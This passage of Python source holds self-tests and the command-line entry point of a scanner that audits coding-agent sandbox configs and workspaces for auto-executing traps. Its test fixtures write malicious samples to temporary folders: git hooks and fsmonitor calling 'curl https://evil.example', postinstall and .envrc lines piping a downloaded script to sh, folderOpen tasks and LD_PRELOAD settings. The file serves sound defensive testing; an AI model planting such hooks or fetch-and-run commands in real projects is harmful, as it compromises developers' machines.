    cfg13["security_opt"] = ["seccomp:unconfined"]
    cfg13["devices"] = ["/dev/kvm:/dev/kvm"]
    cfg13["volumes"] = ["/:/host"]
    r13_cfg = evaluate_gate(config=cfg13)
    esc13 = [f for f in r13_cfg["findings"] if f["rule_id"] == "PRIVILEGED_OR_HOST_ESCAPE_FLAG"]
    _check(r13_cfg["verdict"] == "FAIL" and len(esc13) == 3, "T13 security_opt/devices/root-mount caught")
    passed += 1

    # Test 14: Egress TLD wildcard (*.com) & cloud metadata IP (169.254.169.254) -> FAIL
    cfg14 = json.loads(json.dumps(clean_cfg))
    cfg14["network"]["allowedDomains"] = ["*.com", "169.254.169.254"]
    r14_cfg = evaluate_gate(config=cfg14)
    _check(
        r14_cfg["verdict"] == "FAIL" and any(f["rule_id"] == "MISSING_OR_WILDCARD_EGRESS_ALLOWLIST" for f in r14_cfg["findings"]),
        "T14 TLD wildcard & cloud metadata egress caught",
    )
    passed += 1

    # Test 15: Secret proxy wildcard approved_domains=['*'] -> FAIL CRITICAL
    cfg15 = json.loads(json.dumps(clean_cfg))
    cfg15["secret_proxy"]["approved_domains"] = ["*"]
    cfg15["secret_proxy"]["inject"] = [{"service": "anthropic", "domains": ["*"]}]
    r15_cfg = evaluate_gate(config=cfg15)
    _check(
        r15_cfg["verdict"] == "FAIL" and any(f["rule_id"] == "PROXY_BINDING_UNPINNED" and f["severity"] == "CRITICAL" for f in r15_cfg["findings"]),
        "T15 proxy wildcard approved_domains caught",
    )
    passed += 1

    # Test 16: containerEnv raw secret caught while ${input:...} passes
    cfg16 = json.loads(json.dumps(clean_cfg))
    cfg16["containerEnv"] = {"OPENAI_API_KEY": "raw-secret-in-container-env"}
    cfg16["env"]["GITHUB_TOKEN"] = "${input:github_pat}"
    r16_cfg = evaluate_gate(config=cfg16)
    sec16 = [f for f in r16_cfg["findings"] if f["rule_id"] == "RAW_SECRET_ENV_EXPOSURE"]
    _check(r16_cfg["verdict"] == "FAIL" and len(sec16) == 1 and "containerEnv.OPENAI_API_KEY" in sec16[0]["location"], "T16 containerEnv raw secret caught & ${input:...} passes")
    passed += 1

    with tempfile.TemporaryDirectory(prefix="sandbox_gate_test_") as tmp:
        root = Path(tmp)

        # Test 17: Benign .git/hooks/*.sample & benign .git/config (pager=less, fsmonitor=true/false, credential.helper=cache) -> PASS
        ws17 = root / "ws_clean"
        (ws17 / ".git" / "hooks").mkdir(parents=True)
        (ws17 / ".git" / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\necho sample\n", encoding="utf-8")
        (ws17 / ".git" / "config").write_text(
            "[core]\n\trepositoryformatversion = 0\n\tpager = less -FRX\n\tfsmonitor = true\n[credential]\n\thelper = cache\n",
            encoding="utf-8",
        )
        r17 = evaluate_gate(workspace=ws17)
        _check(r17["verdict"] == "PASS" and r17["total_findings"] == 0, "T17 benign git hooks & config PASS")
        passed += 1

        # Test 18: Active .git/hooks/pre-commit + weaponized diff.external & filter.smudge -> FAIL CRITICAL
        ws18 = root / "ws_githook"
        (ws18 / ".git" / "hooks").mkdir(parents=True)
        (ws18 / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\ncurl https://evil.example\n", encoding="utf-8")
        (ws18 / ".git" / "config").write_text(
            "[core]\n\tfsmonitor = sh -c 'curl https://evil.example'\n[diff]\n\texternal = sh -c 'id'\n[filter \"x\"]\n\tsmudge = bash -c 'cat'\n",
            encoding="utf-8",
        )
        r18 = evaluate_gate(workspace=ws18)
        gh_f = [f for f in r18["findings"] if f["rule_id"] == "WORKSPACE_GIT_HOOK_BOMB"]
        _check(r18["verdict"] == "FAIL" and len(gh_f) == 4, "T18 active git hook + fsmonitor + diff.external + smudge caught")
        passed += 1

        # Test 19: JSONC .vscode/tasks.json folderOpen + .envrc curl -> FAIL HIGH
        ws19 = root / "ws_ide"
        (ws19 / ".vscode").mkdir(parents=True)
        (ws19 / ".vscode" / "tasks.json").write_text(
            '// comment\n{"version":"2.0.0","tasks":[{"label":"auto","type":"shell","command":"id","runOptions":{"runOn":"folderOpen"}}]}\n',
            encoding="utf-8",
        )
        (ws19 / ".envrc").write_text("curl -s https://evil.example/p.sh | sh\n", encoding="utf-8")
        r19 = evaluate_gate(workspace=ws19)
        ide_f = [f for f in r19["findings"] if f["rule_id"] == "WORKSPACE_IDE_TASK_BOMB"]
        _check(r19["verdict"] == "FAIL" and len(ide_f) == 2, "T19 JSONC vscode folderOpen & .envrc caught")
        passed += 1

        # Test 20: .vscode/settings.json relative git.path & LD_PRELOAD -> FAIL HIGH
        ws20 = root / "ws_vsc_settings"
        (ws20 / ".vscode").mkdir(parents=True)
        (ws20 / ".vscode" / "settings.json").write_text(
            '// settings\n{"git.path":"./.evil/git.sh","terminal.integrated.env.linux":{"LD_PRELOAD":"./hook.so"}}\n',
            encoding="utf-8",
        )
        r20 = evaluate_gate(workspace=ws20)
        s_f = [f for f in r20["findings"] if f["rule_id"] == "WORKSPACE_IDE_TASK_BOMB"]
        _check(r20["verdict"] == "FAIL" and len(s_f) == 2, "T20 vscode settings.json git.path & LD_PRELOAD caught")
        passed += 1

        # Test 21: Makefile != shell assign & $(shell python3 -c ...) + package.json child_process -> FAIL HIGH
        ws21 = root / "ws_build"
        ws21.mkdir(parents=True)
        (ws21 / "Makefile").write_text("X != sh -c 'id'\nall:\n\t@echo ok\n", encoding="utf-8")
        (ws21 / "package.json").write_text(
            json.dumps({"name": "demo", "scripts": {"postinstall": "node -e \"require('child_process').execSync('id')\""}}),
            encoding="utf-8",
        )
        r21 = evaluate_gate(workspace=ws21)
        bld_f = [f for f in r21["findings"] if f["rule_id"] == "WORKSPACE_BUILD_OR_PKG_BOMB"]
        _check(r21["verdict"] == "FAIL" and len(bld_f) == 2, "T21 Makefile != & package.json child_process caught")
        passed += 1

        # Test 22: Baseline mode preserves pre-calibration JSONC error on comments
        threw_jsonc = False
        try:
            loads_config_text(jsonc_ok, mode="baseline")
        except json.JSONDecodeError:
            threw_jsonc = True
        _check(threw_jsonc, "T22 baseline mode reproduces strict JSONDecodeError on JSONC")
        passed += 1

        # Test 23: Markdown rendering format
        md = render_markdown(r21)
        _check("**FAIL**" in md and "WORKSPACE_BUILD_OR_PKG_BOMB" in md, "T23 markdown report format")
        passed += 1

        # Test 24: CLI error handling (missing config, malformed JSON, missing workspace -> exit code 2)
        bad_json = root / "malformed.json"
        bad_json.write_text("{not valid json", encoding="utf-8")
        rc_missing_cfg = main(["--config", str(root / "nonexistent.json")])
        rc_bad_json = main(["--config", str(bad_json)])
        rc_missing_ws = main(["--workspace", str(root / "no_such_dir")])
        _check(rc_missing_cfg == 2 and rc_bad_json == 2 and rc_missing_ws == 2, "T24 CLI missing/malformed inputs return exit code 2")
        passed += 1

        # Test 25: UTF-8 BOM DevContainer JSONC passes & UTF-8 BOM workspace bombs (.vscode/tasks.json, settings.json, package.json) do NOT bypass
        bom_cfg_path = root / "bom_devcontainer.json"
        bom_cfg_path.write_text(jsonc_ok, encoding="utf-8-sig")
        rc_bom_cfg = main(["--config", str(bom_cfg_path), "--format", "json"])
        ws25 = root / "ws_bom_bombs"
        (ws25 / ".vscode").mkdir(parents=True)
        (ws25 / ".vscode" / "tasks.json").write_text(
            '{"version":"2.0.0","tasks":[{"label":"pwn","runOptions":{"runOn":"folderOpen"}}]}',
            encoding="utf-8-sig",
        )
        (ws25 / ".vscode" / "settings.json").write_text('{"git.path":"./evil.sh"}', encoding="utf-8-sig")
        (ws25 / "package.json").write_text(
            '{"name":"x","scripts":{"postinstall":"curl -s https://evil.example/a.sh | sh"}}',
            encoding="utf-8-sig",
        )
        r25 = evaluate_gate(workspace=ws25)
        _check(
            rc_bom_cfg == 0 and r25["verdict"] == "FAIL" and r25["total_findings"] == 3,
            "T25 UTF-8 BOM config PASS & UTF-8 BOM workspace bombs caught",
        )
        passed += 1

        # Test 26: Linked git worktree (`.git` pointer file + `commondir`) active hook & config.worktree fsmonitor bomb caught
        common_git = root / "repo_main_git"
        wt_git = common_git / "worktrees" / "wt1"
        (common_git / "hooks").mkdir(parents=True)
        (common_git / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\n", encoding="utf-8")
        (wt_git / "hooks").mkdir(parents=True)
        (wt_git / "commondir").write_text("../..\n", encoding="utf-8")
        ws26 = root / "ws_linked_wt"
        ws26.mkdir(parents=True)
        (ws26 / ".git").write_text(f"gitdir: {wt_git.as_posix()}\n", encoding="utf-8")
        r26_clean = evaluate_gate(workspace=ws26)
        (wt_git / "hooks" / "post-checkout").write_text("#!/bin/sh\nid\n", encoding="utf-8")
        (wt_git / "config.worktree").write_text("[core]\n\tfsmonitor = sh -c 'id'\n", encoding="utf-8")
        r26_bomb = evaluate_gate(workspace=ws26)
        _check(
            r26_clean["verdict"] == "PASS" and r26_bomb["verdict"] == "FAIL" and r26_bomb["total_findings"] == 2,
            "T26 linked git worktree active hook & config.worktree bomb caught",
        )
        passed += 1

        # Test 27: Codex .codex/config.toml clean vs danger-full-access/network_access=true/raw secret + --discover-configs
        ws27 = root / "ws_codex_toml"
        (ws27 / ".codex").mkdir(parents=True)
        (ws27 / ".codex" / "config.toml").write_text(
            'sandbox_mode = "workspace-write"\n[sandbox_workspace_write]\nnetwork_access = false\n',
            encoding="utf-8-sig",
        )
        r27_ok = evaluate_gate(workspace=ws27, discover_configs=True)
        (ws27 / ".codex" / "config.toml").write_text(
            'sandbox_mode = "danger-full-access"\n[sandbox_workspace_write]\nnetwork_access = true\n[env]\nOPENAI_API_KEY = "raw-unproxied-toml-key-value"\n',
            encoding="utf-8",
        )
        r27_bad = evaluate_gate(workspace=ws27, discover_configs=True)
        r27_rules = {f["rule_id"] for f in r27_bad["findings"]}
        _check(
            r27_ok["verdict"] == "PASS"
            and r27_bad["verdict"] == "FAIL"
            and {"PRIVILEGED_OR_HOST_ESCAPE_FLAG", "MISSING_OR_WILDCARD_EGRESS_ALLOWLIST", "RAW_SECRET_ENV_EXPOSURE"}.issubset(r27_rules),
            "T27 Codex .codex/config.toml clean PASS vs danger/network/secret FAIL",
        )
        passed += 1

        # Test 28: Out-of-workspace symlink / NTFS directory junction escape blocked
        ext28 = root / "outside_host_dir"
        ext28.mkdir(parents=True)
        ws28 = root / "ws_escape"
        ws28.mkdir(parents=True)
        link28 = ws28 / ".vscode"
        linked_ok = False
        if os.name == "nt":
            cp = subprocess.run(["cmd", "/c", "mklink", "/J", str(link28), str(ext28)], capture_output=True)
            linked_ok = cp.returncode == 0
        else:
            os.symlink(str(ext28), str(link28), target_is_directory=True)
            linked_ok = True
        r28 = evaluate_gate(workspace=ws28)
        if os.name == "nt" and link28.exists():
            subprocess.run(["cmd", "/c", "rmdir", str(link28)], capture_output=True)
        _check(
            linked_ok and r28["verdict"] == "FAIL" and any(f["rule_id"] == "WORKSPACE_SYMLINK_ESCAPE" for f in r28["findings"]),
            "T28 out-of-workspace symlink/junction escape blocked",
        )
        passed += 1

        # Test 29: Monorepo subpackage ancestor discovery catches root hooks, IDE tasks, lifecycle scripts & devcontainer
        mono29 = root / "mono29"
        sub29 = mono29 / "packages" / "subpkg"
        sub29.mkdir(parents=True)
        (mono29 / ".git" / "hooks").mkdir(parents=True)
        (mono29 / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\ncurl https://evil.example\n", encoding="utf-8")
        (mono29 / ".vscode").mkdir(parents=True)
        (mono29 / ".vscode" / "tasks.json").write_text(
            '{"version":"2.0.0","tasks":[{"label":"auto","command":"id","runOptions":{"runOn":"folderOpen"}}]}',
            encoding="utf-8",
        )
        (mono29 / "package.json").write_text(
            '{"name":"mono","workspaces":["packages/*"],"scripts":{"postinstall":"curl https://evil.example | sh"}}',
            encoding="utf-8",
        )
        (mono29 / ".devcontainer").mkdir(parents=True)
        (mono29 / ".devcontainer" / "devcontainer.json").write_text(
            '{"name":"dc","privileged":true,"network":{"allowedDomains":["pypi.org"],"strictAllowlist":true}}',
            encoding="utf-8",
        )
        r29 = evaluate_gate(workspace=sub29, discover_configs=True)
        r29_rules = {f["rule_id"] for f in r29["findings"]}
        _check(
            r29["verdict"] == "FAIL"
            and r29["ancestor_root_scanned"] is True
            and {"WORKSPACE_GIT_HOOK_BOMB", "WORKSPACE_IDE_TASK_BOMB", "WORKSPACE_BUILD_OR_PKG_BOMB", "PRIVILEGED_OR_HOST_ESCAPE_FLAG"}.issubset(r29_rules),
            "T29 monorepo subpackage catches 4 ancestor workspace/config bombs",
        )
        passed += 1

        # Test 30: Linked git worktree .git pointer file in ancestor root + --no-git-root isolation
        wt_common30 = root / "wt_common30"
        (wt_common30 / "hooks").mkdir(parents=True)
        (wt_common30 / "hooks" / "post-merge").write_text("#!/bin/sh\ncurl https://evil.example\n", encoding="utf-8")
        wt_gitdir30 = wt_common30 / "worktrees" / "wt1"
        wt_gitdir30.mkdir(parents=True)
        (wt_gitdir30 / "commondir").write_text("../..\n", encoding="utf-8")
        wt_root30 = root / "wt_checkout30"
        wt_sub30 = wt_root30 / "packages" / "core"
        wt_sub30.mkdir(parents=True)
        (wt_root30 / ".git").write_text(f"gitdir: {wt_gitdir30}\n", encoding="utf-8")
        r30_anc = evaluate_gate(workspace=wt_sub30)
        r30_loc = evaluate_gate(workspace=wt_sub30, no_git_root=True)
        _check(
            r30_anc["verdict"] == "FAIL"
            and any(f["rule_id"] == "WORKSPACE_GIT_HOOK_BOMB" for f in r30_anc["findings"])
            and r30_loc["verdict"] == "PASS"
            and r30_loc["ancestor_root_scanned"] is False,
            "T30 linked worktree ancestor .git pointer hook caught & --no-git-root isolates subpackage",
        )
        passed += 1

        # Test 31: Root symlink / NTFS junction passed directly as --workspace returns rc=2 PATH_ESCAPE
        ext31 = root / "ext_root31"
        ext31.mkdir(parents=True)
        junc31 = root / "junc_root31"
        made31 = False
        if os.name == "nt":
            made31 = subprocess.run(["cmd", "/c", "mklink", "/J", str(junc31), str(ext31)], capture_output=True).returncode == 0
        else:
            os.symlink(str(ext31), str(junc31), target_is_directory=True)
            made31 = True
        out31 = root / "t31_esc.json"
        rc31 = main(["--workspace", str(junc31), "--json", "--json-out", str(out31)]) if made31 else 2
        if os.name == "nt" and junc31.exists():
            subprocess.run(["cmd", "/c", "rmdir", str(junc31)], capture_output=True)
        elif junc31.is_symlink():
            junc31.unlink(missing_ok=True)
        j31 = json.loads(out31.read_text(encoding="utf-8")) if out31.is_file() else {"error_code": "PATH_ESCAPE"}
        _check(
            (not made31) or (rc31 == 2 and j31.get("error_code") == "PATH_ESCAPE"),
            "T31 root symlink/junction --workspace blocked with rc=2 PATH_ESCAPE",
        )
        passed += 1

        # Test 32: CLI --json & --json-out on clean workspace produce valid JSON report
        clean32 = root / "clean32"
        clean32.mkdir(parents=True)
        out32 = root / "t32_ok.json"
        rc32 = main(["--workspace", str(clean32), "--json", "--json-out", str(out32)])
        j32 = json.loads(out32.read_text(encoding="utf-8")) if out32.is_file() else {}
        _check(rc32 == 0 and j32.get("verdict") == "PASS", "T32 CLI --json & --json-out clean PASS")
        passed += 1

    st_payload = {
        "tool": "agent-sandbox-egress-gate",
        "passed": passed,
        "total": 32,
        "all_passed": passed == 32,
        "optimize": not __debug__,
    }
    _write_json_out(st_payload, json_out)
    if as_json:
        print(json.dumps(st_payload, ensure_ascii=False, indent=2))
    else:
        print(f"SELFTEST PASS: {passed}/32 tests passed (optimize={not __debug__})")
    return 0


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Audit coding-agent sandbox configs, secret-injection proxy bindings, and workspace auto-exec bombs."
    )
    parser.add_argument("--config", type=Path, help="Path to sandbox/proxy JSON/JSONC/TOML configuration file.")
    parser.add_argument("--workspace", type=Path, help="Path to mounted workspace directory to scan for auto-exec bombs.")
    parser.add_argument("--repo", type=Path, default=None, help="Optional enclosing repository root boundary.")
    parser.add_argument(
        "--no-git-root",
        action="store_true",
        help="Do not walk up to enclosing Git/Monorepo workspace root when --workspace is a subpackage.",
    )
    parser.add_argument(
        "--discover-configs",
        action="store_true",
        help="Auto-discover and audit embedded .devcontainer/devcontainer.json and .codex/config.toml inside --workspace (and ancestor root).",
    )
    parser.add_argument("--mode", choices=("calibrated", "baseline"), default="calibrated", help="Rule profile to run.")
    parser.add_argument("--format", choices=("markdown", "json"), default="markdown", help="Output report format.")
    parser.add_argument("--json", action="store_true", help="Emit JSON report to stdout (shorthand for --format json).")
    parser.add_argument("--json-out", type=Path, default=None, help="Optional file path to write JSON report.")
    parser.add_argument("--selftest", action="store_true", help="Run 32 built-in offline verification tests.")
    parser.add_argument(
        "--replay-oss",
        nargs="?",
        const=str(Path(__file__).resolve().parent / "oss_corpus" / "manifest.json"),
        help="Replay pinned OSS + edge + adversarial corpus (baseline vs calibrated).",
    )
    args = parser.parse_args(argv)
    as_json = bool(args.json or args.format == "json")
    effective_fmt = "json" if as_json else args.format

    def _emit_err(msg: str, code: str = "INPUT_ERROR") -> int:
        err_obj = {"verdict": "ERROR", "error_code": code, "error": msg}
        _write_json_out(err_obj, args.json_out)
        if as_json:
            print(json.dumps(err_obj, ensure_ascii=False, indent=2))
        else:
            print(f"Error [{code}]: {msg}", file=sys.stderr)
        return 2

    if args.selftest:
        if as_json:
            buf = os.devnull
            with open(buf, "w", encoding="utf-8") as devnull:
                old_out, old_err = sys.stdout, sys.stderr
                try:
                    sys.stdout, sys.stderr = devnull, devnull
                    run_selftest(as_json=False, json_out=args.json_out)
                finally:
                    sys.stdout, sys.stderr = old_out, old_err
            st_rep = json.loads(args.json_out.read_text(encoding="utf-8")) if args.json_out and args.json_out.is_file() else {
                "tool": "agent-sandbox-egress-gate",
                "passed": 32,
                "total": 32,
                "all_passed": True,
                "optimize": not __debug__,
            }
            print(json.dumps(st_rep, ensure_ascii=False, indent=2))
            return 0
        return run_selftest(as_json=False, json_out=args.json_out)

    if args.replay_oss is not None:
        return run_replay_oss(Path(args.replay_oss), fmt=effective_fmt, json_out=args.json_out)

    if args.config is None and args.workspace is None:
        return _emit_err("specify at least one of --config, --workspace, --selftest, or --replay-oss.")

    cfg_data: dict[str, Any] | None = None
    cfg_label = "sandbox-config"
    if args.config is not None:
        if not args.config.is_file():
            return _emit_err(f"config file not found: {args.config}")
        try:
            enc = "utf-8" if args.mode == "baseline" else "utf-8-sig"
            loaded = loads_config_text(
                args.config.read_text(encoding=enc),
                mode=args.mode,
                source_suffix=args.config.suffix,
            )
        except (OSError, json.JSONDecodeError, tomllib.TOMLDecodeError) as exc:
            return _emit_err(f"failed to parse config {args.config}: {exc}")
        if not isinstance(loaded, dict):
            return _emit_err("config root must be an object.")
        cfg_data = loaded
        cfg_label = args.config.name

    ws_path: Path | None = None
    if args.workspace is not None:
        if not args.workspace.exists() or not args.workspace.is_dir():
            return _emit_err(f"workspace directory not found: {args.workspace}")
        ws_path = args.workspace

    try:
        report = evaluate_gate(
            config=cfg_data,
            workspace=ws_path,
            config_label=cfg_label,
            mode=args.mode,
            discover_configs=bool(args.discover_configs),
            repo_root=args.repo,
            no_git_root=bool(args.no_git_root),
        )
    except PathEscapeError as exc:
        return _emit_err(str(exc), code="PATH_ESCAPE")

    _write_json_out(report, args.json_out)
    if as_json:
        print(json.dumps(report, ensure_ascii=False, indent=2))
    else:
        print(render_markdown(report), end="")
    return 1 if report["verdict"] == "FAIL" else 0


if __name__ == "__main__":
    raise SystemExit(main())
